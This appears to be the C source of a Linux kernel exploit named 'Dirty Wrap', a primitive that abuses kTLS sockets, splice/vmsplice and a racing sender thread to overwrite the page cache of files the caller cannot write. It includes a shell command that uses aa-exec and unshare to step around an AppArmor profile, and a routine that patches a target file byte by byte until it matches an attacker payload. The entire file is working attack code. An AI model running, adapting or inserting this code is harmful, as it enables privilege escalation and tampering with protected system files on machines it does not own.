/*
 * SPDX-License-Identifier: MIT
 *
 * Dirty Wrap - shared kTLS page-cache write primitive.
 */

#define _GNU_SOURCE

#include "utils.h"

#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <netinet/in.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdatomic.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/types.h>
#include <sys/uio.h>
#include <time.h>
#include <unistd.h>

#ifndef SOL_TCP
#define SOL_TCP 6
#endif
#ifndef TCP_ULP
#define TCP_ULP 31
#endif
#ifndef SOL_TLS
#define SOL_TLS 282
#endif
#ifndef TLS_TX
#define TLS_TX 1
#endif
#ifndef MSG_MORE
#define MSG_MORE 0x8000
#endif
#ifndef MSG_DONTWAIT
#define MSG_DONTWAIT 0x40
#endif
#ifndef SPLICE_F_MORE
#define SPLICE_F_MORE 4
#endif

/* TLS 1.2, TLS_CIPHER_AES_GCM_128, all-zero iv/key/salt/seq. */
static const unsigned char tls_crypto_info[40] = {
    0x03, 0x03, 0x33,
};

static const char fill_bytes[16] = "CCCCCCCCCCCCCCCC";

static int g_sock = -1;
static int g_pipefd[2] = { -1, -1 };
static int g_sp[2] = { -1, -1 };
static unsigned char g_race_payload[DIRTYWRAP_RACE_CHUNK_MAX + 1];
static size_t g_race_payload_len;
static atomic_int g_race_step = 0;

static unsigned char g_gadget_buf[4096];
static unsigned char g_drain_buf[1 << 20];

static void die(const char *what)
{
    fprintf(stderr, "DirtyWrap: %s: %s\n", what, strerror(errno));
    exit(EXIT_FAILURE);
}

static int send_all(int fd, const void *buf, size_t len, int flags)
{
    const unsigned char *p = buf;

    while (len > 0) {
        ssize_t n = send(fd, p, len, flags);
        if (n < 0) {
            if (errno == EINTR)
                continue;
            return -1;
        }
        if (n == 0) {
            errno = EPIPE;
            return -1;
        }
        p += n;
        len -= (size_t)n;
    }
    return 0;
}

static void *race_sender(void *arg)
{
    (void)arg;

    for (;;) {
        int step = atomic_load_explicit(&g_race_step, memory_order_acquire);

        if (step == 1) {
            if (send_all(g_sock, g_race_payload, 1, MSG_MORE) < 0)
                die("race send single byte");
            atomic_store_explicit(&g_race_step, 2, memory_order_release);
        } else if (step == 3) {
            if (send_all(g_sock, g_race_payload, g_race_payload_len,
                         MSG_MORE) < 0)
                die("race send payload");
            atomic_store_explicit(&g_race_step, 4, memory_order_release);
        } else {
            sched_yield();
        }
    }

    return NULL;
}

static int first_wrong_byte(int target, off_t base_off,
                            const unsigned char *payload, size_t payload_len,
                            unsigned char *scratch)
{
    ssize_t got = pread(target, scratch, payload_len, base_off);

    if (got < 0)
        die("pread target");
    if ((size_t)got != payload_len) {
        fprintf(stderr, "DirtyWrap: short read from target\n");
        exit(EXIT_FAILURE);
    }

    for (size_t i = 0; i < payload_len; i++) {
        if (scratch[i] != payload[i])
            return (int)i;
    }
    return -1;
}

static void set_failed_step(const char **failed_step, const char *step)
{
    if (failed_step)
        *failed_step = step;
}

int dirtywrap_init(const char **failed_step)
{
    int sock;
    struct sockaddr_in addr;
    socklen_t addr_len;
    pthread_t thread;
    int err;

    set_failed_step(failed_step, NULL);
    signal(SIGPIPE, SIG_IGN);

    sock = socket(AF_INET, SOCK_STREAM, 0);
    if (sock < 0) {
        set_failed_step(failed_step, "socket");
        return DIRTYWRAP_INIT_ERROR;
    }

    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_addr.s_addr = htonl(INADDR_ANY);
    addr.sin_port = 0;

    if (bind(sock, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
        set_failed_step(failed_step, "bind");
        return DIRTYWRAP_INIT_ERROR;
    }
    addr_len = sizeof(addr);
    if (getsockname(sock, (struct sockaddr *)&addr, &addr_len) < 0) {
        set_failed_step(failed_step, "getsockname");
        return DIRTYWRAP_INIT_ERROR;
    }
    if (connect(sock, (struct sockaddr *)&addr, addr_len) < 0) {
        set_failed_step(failed_step, "connect");
        return DIRTYWRAP_INIT_ERROR;
    }

    if (system("aa-exec -p rpm unshare -Urn ip l a x type bond 2>/dev/null"
               " || unshare -Urn ip l a x type bond 2>/dev/null") < 0) {
        set_failed_step(failed_step, "system");
        return DIRTYWRAP_INIT_ERROR;
    }

    if (setsockopt(sock, SOL_TCP, TCP_ULP, "tls", 3) < 0) {
        set_failed_step(failed_step, "setsockopt(TCP_ULP)");
        return DIRTYWRAP_INIT_UNAVAILABLE;
    }
    if (setsockopt(sock, SOL_TLS, TLS_TX, tls_crypto_info,
                   sizeof(tls_crypto_info)) < 0) {
        set_failed_step(failed_step, "setsockopt(TLS_TX)");
        return DIRTYWRAP_INIT_UNAVAILABLE;
    }

    if (pipe(g_pipefd) < 0) {
        set_failed_step(failed_step, "pipe");
        return DIRTYWRAP_INIT_ERROR;
    }
    if (socketpair(AF_UNIX, SOCK_STREAM, 0, g_sp) < 0) {
        set_failed_step(failed_step, "socketpair");
        return DIRTYWRAP_INIT_ERROR;
    }

    g_sock = sock;
    err = pthread_create(&thread, NULL, race_sender, NULL);
    if (err != 0) {
        errno = err;
        set_failed_step(failed_step, "pthread_create");
        return DIRTYWRAP_INIT_ERROR;
    }
    pthread_detach(thread);

    return DIRTYWRAP_INIT_OK;
}

int dirtywrap_patch_file(int target, off_t base_off,
                         const unsigned char *payload, size_t payload_len,
                         unsigned timeout_seconds)
{
    struct iovec gadget_iov;
    struct timespec start = { 0, 0 };
    unsigned char *scratch;
    int timed = timeout_seconds != 0;
    int deterministic = 1;
    int pos;

    if (payload_len == 0)
        return DIRTYWRAP_PATCH_OK;

    scratch = malloc(payload_len);
    if (!scratch)
        die("malloc");

    if (timed && clock_gettime(CLOCK_MONOTONIC, &start) < 0)
        die("clock_gettime");

    gadget_iov.iov_base = g_gadget_buf;
    gadget_iov.iov_len = 1;

    pos = first_wrong_byte(target, base_off, payload, payload_len, scratch);

    while (pos >= 0) {
        size_t n = payload_len - (size_t)pos;
        size_t page_left =
            DIRTYWRAP_PAGE_SIZE -
            (size_t)((base_off + (off_t)pos) % DIRTYWRAP_PAGE_SIZE);

        if (deterministic && n > DIRTYWRAP_DET_CHUNK_MAX)
            n = DIRTYWRAP_DET_CHUNK_MAX;
        if (n > page_left)
            n = page_left;

        if (deterministic) {
            (void)lseek(target, base_off + (off_t)pos, SEEK_SET);
            (void)splice(target, NULL, g_pipefd[1], NULL, n, 0);
            (void)splice(g_pipefd[0], NULL, g_sock, NULL, n, SPLICE_F_MORE);
            if (send_all(g_sp[0], fill_bytes, 16, 0) < 0)
                die("send sp[0]");
            (void)splice(g_sp[1], NULL, g_pipefd[1], NULL, 16, 0);
            (void)splice(g_pipefd[0], NULL, g_sock, NULL, 16, SPLICE_F_MORE);
            if (send_all(g_sock, payload + pos, n, MSG_MORE) < 0)
                die("send payload");
        } else {
            size_t filler;

            if (n > DIRTYWRAP_RACE_CHUNK_MAX)
                n = DIRTYWRAP_RACE_CHUNK_MAX;
            filler = 16 - n;

            g_race_payload[0] = 0x90;
            memcpy(g_race_payload + 1, payload + pos, n);
            g_race_payload_len = n + 1;
            atomic_store_explicit(&g_race_step, 1, memory_order_release);

            while (atomic_load_explicit(&g_race_step,
                                        memory_order_acquire) != 2)
                sched_yield();

            if (send_all(g_sp[0], fill_bytes, filler, 0) < 0)
                die("send sp[0]");
            (void)lseek(target, base_off + (off_t)pos, SEEK_SET);
            (void)splice(target, NULL, g_pipefd[1], NULL, n, 0);
            (void)splice(g_sp[1], NULL, g_pipefd[1], NULL, filler, 0);
            (void)vmsplice(g_pipefd[1], &gadget_iov, 1, 0);
            atomic_store_explicit(&g_race_step, 3, memory_order_release);

            (void)splice(g_pipefd[0], NULL, g_sock, NULL, n + filler + 1, 0);

            while (atomic_load_explicit(&g_race_step,
                                        memory_order_acquire) != 4)
                sched_yield();
            atomic_store_explicit(&g_race_step, 0, memory_order_release);
        }

        if (send_all(g_sock, "Z", 1, 0) < 0)
            die("flush record");
        (void)recv(g_sock, g_drain_buf, sizeof(g_drain_buf), MSG_DONTWAIT);

        int next = first_wrong_byte(target, base_off, payload, payload_len,
                                    scratch);
        if (deterministic && next == pos)
            deterministic = 0;
        pos = next;

        if (pos >= 0 && timed) {
            struct timespec now;
            time_t sec;
            long nsec;

            if (clock_gettime(CLOCK_MONOTONIC, &now) < 0)
                die("clock_gettime");
            sec = now.tv_sec - start.tv_sec;
            nsec = now.tv_nsec - start.tv_nsec;
            if (nsec < 0) {
                sec--;
                nsec += 1000000000L;
            }
            if (sec >= (time_t)timeout_seconds) {
                free(scratch);
                return DIRTYWRAP_PATCH_TIMEOUT;
            }
        }
    }

    free(scratch);
    return DIRTYWRAP_PATCH_OK;
}
